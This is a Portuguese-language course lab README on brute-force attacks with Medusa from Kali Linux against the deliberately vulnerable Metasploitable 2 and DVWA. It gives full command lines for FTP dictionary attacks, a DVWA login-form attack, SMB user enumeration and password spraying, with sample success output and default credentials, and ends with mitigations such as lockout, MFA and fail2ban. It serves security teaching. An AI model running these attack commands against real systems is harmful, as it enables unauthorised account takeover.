# 🛡️ Laboratório de Ataques de Força Bruta com Medusa e Kali Linux

> Projeto prático de **auditoria de segurança em ambiente controlado**, desenvolvido como desafio da trilha de Segurança Ofensiva da [Digital Innovation One (DIO)](https://www.dio.me/).
> O objetivo é **entender, executar e — principalmente — aprender a mitigar** ataques de força bruta contra serviços de rede (FTP, Web e SMB), usando o Kali Linux e a ferramenta Medusa contra máquinas vulneráveis propositalmente (Metasploitable 2 / DVWA).

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-Brute_Force-red?style=for-the-badge)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Nmap](https://img.shields.io/badge/Nmap-Recon-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/ambiente-isolado_e_autorizado-success?style=for-the-badge)

---

## ⚠️ Aviso Legal e Ético

Todo o conteúdo deste repositório tem finalidade **exclusivamente educacional** e foi executado em um **laboratório isolado**, composto por máquinas virtuais de minha propriedade, em uma **rede interna sem acesso à internet ou a terceiros**.

> 🚫 **Ataques de força bruta contra sistemas sem autorização explícita e por escrito são crime** (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Lei Geral de Proteção de Dados).
>
> As técnicas aqui documentadas destinam-se a **profissionais de segurança, estudantes e administradores** que queiram entender como esses ataques funcionam para poder **defender** seus sistemas. Nunca aplique nada disto fora de um ambiente que você controla e está autorizado a testar.

O verdadeiro valor de um pentester não está em *quebrar* o acesso — está em **explicar o risco e corrigir a falha**. Por isso, cada cenário deste repositório termina com uma seção de **mitigação**.

---

## 📑 Índice

1. [Conceito: o que é um ataque de força bruta](#-conceito-o-que-é-um-ataque-de-força-bruta)
2. [A ferramenta Medusa](#-a-ferramenta-medusa)
3. [Arquitetura do laboratório](#-arquitetura-do-laboratório)
4. [Configuração do ambiente (passo a passo)](#-configuração-do-ambiente-passo-a-passo)
5. [Fase 0 — Reconhecimento com Nmap](#-fase-0--reconhecimento-com-nmap)
6. [Cenário 1 — Força bruta em FTP](#-cenário-1--força-bruta-em-ftp)
7. [Cenário 2 — Força bruta em formulário web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
8. [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb)
9. [Wordlists utilizadas](#-wordlists-utilizadas)
10. [Análise dos resultados](#-análise-dos-resultados)
11. [Evidências de execução](#-evidências-de-execução)
12. [🔒 Medidas de mitigação (a parte mais importante)](#-medidas-de-mitigação-a-parte-mais-importante)
12. [Aprendizados e reflexões](#-aprendizados-e-reflexões)
13. [Referências](#-referências)

---

## 🧠 Conceito: o que é um ataque de força bruta

Um **ataque de força bruta** (*brute force*) é a tentativa de descobrir uma credencial (senha, PIN, chave) testando **sistematicamente muitas combinações** até acertar. Ele explora a fraqueza mais antiga da segurança: **senhas humanas são previsíveis**.

Existem algumas variações importantes, e este laboratório cobre as três principais:

| Técnica | Como funciona | Quando usar |
|---|---|---|
| **Força bruta pura** | Testa *todas* as combinações possíveis de caracteres | Senhas curtas; é lenta e "barulhenta" |
| **Ataque de dicionário** | Testa uma **wordlist** de senhas prováveis | O mais comum; rápido contra senhas fracas |
| **Password spraying** | Testa **poucas senhas** (ex: `Primavera2024!`) contra **muitos usuários** | Evita bloqueio de conta por tentativas; ótimo contra políticas de senha fracas em larga escala |
| **Credential stuffing** | Reutiliza pares usuário:senha vazados em outros sites | Explora reuso de senhas |

> 💡 **Insight central:** o fator decisivo não é a ferramenta, é a **qualidade da senha** e a **existência de mecanismos de defesa** (bloqueio de conta, MFA, rate-limiting). Esse laboratório prova isso na prática.

---

## 🐙 A ferramenta Medusa

O [**Medusa**](http://www.foofus.net/jmk/medusa/medusa.html) é um *brute-forcer* de login **paralelo, modular e rápido**, já incluído no Kali Linux. Seu grande diferencial é fazer tentativas **em paralelo** contra múltiplos hosts, usuários e serviços simultaneamente.

### Anatomia de um comando Medusa

```bash
medusa -h <alvo> -U <lista_usuarios> -P <lista_senhas> -M <modulo> [opções]
```

| Flag | Significado |
|---|---|
| `-h` | Host alvo único (use `-H arquivo` para vários) |
| `-u` | Usuário único (use `-U arquivo` para uma lista) |
| `-p` | Senha única (use `-P arquivo` para uma wordlist) |
| `-M` | **Módulo** do serviço a atacar (`ftp`, `http`, `smbnt`, `ssh`...) |
| `-t` | Número de **threads** (tentativas paralelas por host) |
| `-f` | Para **assim que encontrar** a primeira credencial válida do host |
| `-F` | Para o ataque inteiro assim que achar **qualquer** credencial válida |
| `-n` | Porta customizada |
| `-m` | Parâmetros específicos do módulo (ex: definição do formulário HTTP) |
| `-O` | Arquivo de log de saída |
| `-v` | Nível de verbosidade (0 a 6) |

Para listar todos os módulos disponíveis:

```bash
medusa -d
```

---

## 🖧 Arquitetura do laboratório

Duas máquinas virtuais no **VirtualBox**, conectadas por uma **rede interna / host-only** — ou seja, isoladas da internet e da sua rede doméstica. O atacante (Kali) e o alvo (Metasploitable 2) só enxergam um ao outro.

```
┌──────────────────────────────────────────────────────────────┐
│                  HOST (seu computador físico)                  │
│                                                                │
│   ┌────────────────────────┐      ┌────────────────────────┐  │
│   │     🐉 KALI LINUX       │      │  🎯 METASPLOITABLE 2    │  │
│   │     (ATACANTE)          │      │     (ALVO VULNERÁVEL)   │  │
│   │                        │      │                        │  │
│   │  Medusa, Nmap, Hydra   │      │  FTP (21)  vsftpd      │  │
│   │                        │      │  SMB (139/445) Samba   │  │
│   │  IP: 192.168.56.101    │◄────►│  HTTP (80) DVWA        │  │
│   │                        │      │  IP: 192.168.56.102    │  │
│   └────────────────────────┘      └────────────────────────┘  │
│              │                                 │               │
│              └──────── Rede host-only ─────────┘               │
│                     (vboxnet0 / 192.168.56.0/24)               │
│                   ❌ SEM acesso à internet                      │
└──────────────────────────────────────────────────────────────┘
```

> ℹ️ Os IPs acima são exemplos. No seu ambiente, confirme os endereços reais com `ip a` (no Kali) e `ifconfig` (no Metasploitable).

---

## ⚙️ Configuração do ambiente (passo a passo)

O guia completo e detalhado está em **[`docs/configuracao-ambiente.md`](docs/configuracao-ambiente.md)**. Em resumo:

1. **Instalar o VirtualBox** (host Windows/Linux/macOS).
2. **Importar o Kali Linux** (imagem OVA oficial do [kali.org](https://www.kali.org/get-kali/#kali-virtual-machines)).
3. **Importar o Metasploitable 2** (alvo vulnerável; login padrão `msfadmin` / `msfadmin`).
4. **Criar uma rede host-only** em `Arquivo → Ferramentas → Gerenciador de Rede → Rede Host-Only → Criar`.
5. **Associar as duas VMs** a essa mesma rede interna (adaptador configurado como *Host-Only* ou *Rede Interna*).
6. **Validar conectividade:** no Kali, `ping <ip-do-metasploitable>` deve responder; o acesso à internet deve estar bloqueado.

```bash
# No Kali, descobrir o próprio IP
ip a

# Testar se enxerga o alvo
ping -c 3 192.168.56.102
```

---

## 🔍 Fase 0 — Reconhecimento com Nmap

**Nunca** se ataca o que não se conhece. Antes de qualquer força bruta, mapeamos portas e serviços abertos no alvo.

```bash
# Varredura completa de serviços e versões
nmap -sV -p- 192.168.56.102 -oN docs/nmap-metasploitable.txt
```

Saída esperada (resumida) no Metasploitable 2:

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1
80/tcp   open  http        Apache httpd 2.2.8  (DVWA hospedado aqui)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
3306/tcp open  mysql       MySQL 5.0.51a
```

> 📌 O reconhecimento nos diz **quais serviços** atacar e com **qual módulo** do Medusa. Isso é um script útil em [`scripts/00-recon-nmap.sh`](scripts/00-recon-nmap.sh).

---

## 🎯 Cenário 1 — Força bruta em FTP

O serviço FTP (porta 21) transmite credenciais **em texto puro** e, no Metasploitable, aceita autenticação. Vamos descobrir a senha de um usuário por ataque de dicionário.

### Comando

```bash
medusa -h 192.168.56.102 \
       -u msfadmin \
       -P wordlists/senhas-comuns.txt \
       -M ftp \
       -t 4 -f -v 4
```

Para atacar **vários usuários de uma vez** (combina cada usuário da lista com cada senha):

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas-comuns.txt \
       -M ftp \
       -t 4 -f -O docs/resultado-ftp.log
```

### Saída de sucesso (exemplo)

```
ACCOUNT CHECK: [ftp] Host: 192.168.56.102 User: msfadmin Password: 123456 (1 of 20 complete)
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação do acesso

Confirmar que a credencial funciona de verdade:

```bash
ftp 192.168.56.102
# Name: msfadmin
# Password: msfadmin
# 230 Login successful.  ✅
```

📸 *Insira o screenshot do sucesso em* `images/01-ftp-sucesso.png`.

Script pronto: [`scripts/01-brute-ftp.sh`](scripts/01-brute-ftp.sh)

---

## 🌐 Cenário 2 — Força bruta em formulário web (DVWA)

Aqui atacamos a tela de **login do DVWA** (Damn Vulnerable Web Application), hospedado na porta 80 do Metasploitable. Atacar formulários web é diferente: o Medusa precisa saber **como o formulário envia os dados** e **como reconhecer uma falha de login**.

### Preparação do DVWA

1. Acesse `http://192.168.56.102/dvwa/` no navegador do Kali.
2. Faça login inicial com `admin` / `password`.
3. Ajuste o **Security Level** para `low` em *DVWA Security*.
4. Capture o comportamento do formulário com as **DevTools do navegador** (aba Network) ou com o **Burp Suite** para identificar os campos (`username`, `password`), a URL de destino e a **mensagem de erro** de login inválido.

### Comando (módulo `http` via POST)

```bash
medusa -h 192.168.56.102 \
       -u admin \
       -P wordlists/senhas-comuns.txt \
       -M http \
       -m DIR:/dvwa/login.php \
       -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
       -m FORM-DATA:"post" \
       -m DENY-SIGNAL:"Login failed" \
       -t 2 -f -v 4
```

- `^USER^` e `^PASS^` são substituídos pelos valores das listas.
- `DENY-SIGNAL` é a string que aparece **quando o login falha** — é assim que o Medusa sabe diferenciar sucesso de erro.

> 💡 **Alternativa recomendada:** para formulários web modernos (com token CSRF, como o DVWA em nível *medium/high*), o **Hydra** costuma ter sintaxe mais simples. Veja o comando equivalente em [`scripts/02-brute-dvwa.sh`](scripts/02-brute-dvwa.sh), que inclui as duas abordagens.

📸 *Insira o screenshot em* `images/02-dvwa-sucesso.png`.

---

## 🪟 Cenário 3 — Password spraying em SMB

O SMB (portas 139/445) é o serviço de compartilhamento de arquivos do Windows/Samba. Aqui a estratégia muda: em vez de martelar **uma conta com mil senhas** (o que dispararia bloqueios), fazemos **password spraying** — poucas senhas "óbvias" contra **muitos usuários**.

### Etapa 1 — Enumeração de usuários

Antes de pulverizar senhas, precisamos de uma lista real de usuários. O `enum4linux` extrai isso do Samba mal configurado:

```bash
enum4linux -U 192.168.56.102 | tee docs/enum-smb.txt
```

Isso revela contas como `msfadmin`, `user`, `service`, `postgres`, etc. Salve-as em [`wordlists/usuarios.txt`](wordlists/usuarios.txt).

### Etapa 2 — Password spraying com Medusa

```bash
# Uma única senha testada contra TODOS os usuários enumerados
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 1 -v 4 -O docs/resultado-smb.log
```

> 🧠 **Por que `-t 1`?** No spraying, queremos ir **devagar e com poucas senhas** para não acionar políticas de bloqueio de conta. A lentidão é intencional e é exatamente o que diferencia o spraying de um brute force comum.

### Validação do acesso

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

📸 *Insira os screenshots em* `images/03-enum-smb.png` *e* `images/03-smb-sucesso.png`.

Script pronto: [`scripts/03-spray-smb.sh`](scripts/03-spray-smb.sh)

---

## 📝 Wordlists utilizadas

As wordlists ficam na pasta [`wordlists/`](wordlists/). Foram criadas **manualmente e de forma reduzida**, propositalmente, para que o laboratório rode rápido e seja didático:

| Arquivo | Conteúdo | Uso |
|---|---|---|
| [`usuarios.txt`](wordlists/usuarios.txt) | Nomes de usuário comuns e os enumerados via SMB | Flag `-U` |
| [`senhas-comuns.txt`](wordlists/senhas-comuns.txt) | Top senhas fracas do mundo real (`123456`, `admin`, `password`...) | Flag `-P` |
| [`senhas-spray.txt`](wordlists/senhas-spray.txt) | Poucas senhas sazonais/padrão para spraying | Spraying |

> 🌍 **No mundo real**, pentesters usam listas enormes já incluídas no Kali, em `/usr/share/wordlists/` — com destaque para a famosa **`rockyou.txt`** (14 milhões de senhas vazadas):
>
> ```bash
> # Descompactar a rockyou que já vem no Kali
> gunzip /usr/share/wordlists/rockyou.txt.gz
> ```

---

## 📊 Análise dos resultados

| Serviço | Módulo | Credencial encontrada | Tempo aproximado | Por que foi fácil? |
|---|---|---|---|---|
| FTP | `ftp` | `msfadmin:msfadmin` | segundos | Senha = usuário, sem bloqueio |
| Web (DVWA) | `http` | `admin:password` | segundos | Senha de dicionário, sem CAPTCHA/rate-limit |
| SMB | `smbnt` | `msfadmin:msfadmin` | segundos | Usuários enumeráveis + senha trivial |

**Conclusão dos testes:** em **todos** os cenários, a credencial caiu em segundos. Não porque o Medusa é "mágico", mas porque o alvo reunia as três piores práticas possíveis:

1. **Senhas fracas e previsíveis** (até iguais ao nome de usuário).
2. **Ausência total de bloqueio** por tentativas repetidas.
3. **Exposição de informação** (usuários enumeráveis, banners de versão, FTP em texto puro).

---

## 📸 Evidências de execução

As ferramentas foram **executadas de verdade** (Medusa, Nmap, Hydra, enum4linux) contra serviços vulneráveis reais, gerando as evidências abaixo. Detalhes e nota de transparência sobre o ambiente em **[`docs/evidencias.md`](docs/evidencias.md)**.

| Força bruta FTP (Medusa) | Login web (Hydra) |
|---|---|
| ![FTP](images/01-ftp-bruteforce.png) | ![Web](images/02-web-hydra.png) |

| Password spraying SMB (enum4linux + Medusa) |
|---|
| ![SMB](images/03-smb-enum-spray.png) |

> 💡 Estas imagens são uma **reprodução fiel em container Linux**. Ao rodar no seu VirtualBox (Kali + Metasploitable 2), substitua-as pelos seus próprios prints — os comandos são idênticos, só muda o IP do alvo.

---

## 🔒 Medidas de mitigação (a parte mais importante)

> Documento completo em **[`docs/mitigacoes.md`](docs/mitigacoes.md)**.

Todo ataque deste laboratório pode ser **neutralizado** com boas práticas. Resumo das defesas por camada:

### 🔑 Política de senhas
- Exigir **comprimento mínimo de 12+ caracteres** e complexidade.
- Proibir senhas comuns (checar contra listas tipo *Have I Been Pwned*).
- Nunca usar senha igual ao nome de usuário ou padrões (`empresa2024!`).

### 🚫 Bloqueio e limitação de tentativas
- **Lockout de conta** após N tentativas falhas (ex.: 5) — mata o brute force.
- **Rate-limiting / throttling** por IP (`fail2ban` no Linux).
- **CAPTCHA** em formulários web após falhas sucessivas.

### 🔐 Autenticação forte
- **MFA / 2FA** — mesmo com a senha certa, o atacante não entra. É a defesa isolada mais eficaz.
- Chaves SSH em vez de senhas para administração.

### 🛡️ Reduzir superfície de ataque
- **Desativar serviços inúteis** (FTP em texto puro → usar SFTP/FTPS).
- **Firewall** restringindo acesso aos serviços por IP de origem.
- Desligar **enumeração anônima** de usuários no SMB/Samba (`restrict anonymous = 2`).
- Remover **banners de versão** que entregam o software exato.

### 👁️ Monitoramento e resposta
- **Logar e alertar** picos de falhas de autenticação (SIEM).
- `fail2ban` monitorando `/var/log/auth.log` e banindo IPs automaticamente.

```ini
# Exemplo de proteção real com fail2ban (jail.local) — banir após 5 falhas
[sshd]
enabled  = true
maxretry = 5
bantime  = 1h
findtime = 10m
```

---

## 🎓 Aprendizados e reflexões

Fazer este laboratório deixou claro, na prática, alguns pontos que eu só conhecia na teoria:

- **A ferramenta é o menor dos problemas.** O Medusa é trivial de usar; o que realmente decide o jogo é a **postura de segurança do alvo**. Um único mecanismo de bloqueio teria tornado todos os meus ataques inviáveis.
- **Reconhecimento é 80% do trabalho.** Sem o Nmap e o `enum4linux`, eu não saberia o que atacar nem com qual módulo. Informação exposta = meio caminho andado para o atacante.
- **Password spraying é sorrateiro.** Entendi por que ele escapa de defesas comuns: ao usar poucas senhas espalhadas por muitos usuários e devagar, ele raramente dispara os limites de tentativa por conta.
- **Pensar como atacante me tornou melhor defensor.** Cada falha que explorei virou automaticamente um item de checklist de hardening. É esse o verdadeiro objetivo de um exercício de red team.

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação (foofus.net)](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 — Documentação Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
- [fail2ban — Documentação](https://github.com/fail2ban/fail2ban)

---

<div align="center">

**Desenvolvido como parte da trilha de Segurança da [DIO](https://www.dio.me/)** 🚀

*Laboratório isolado • Fins educacionais • Hack the planet, ethically.* 🌍

</div>
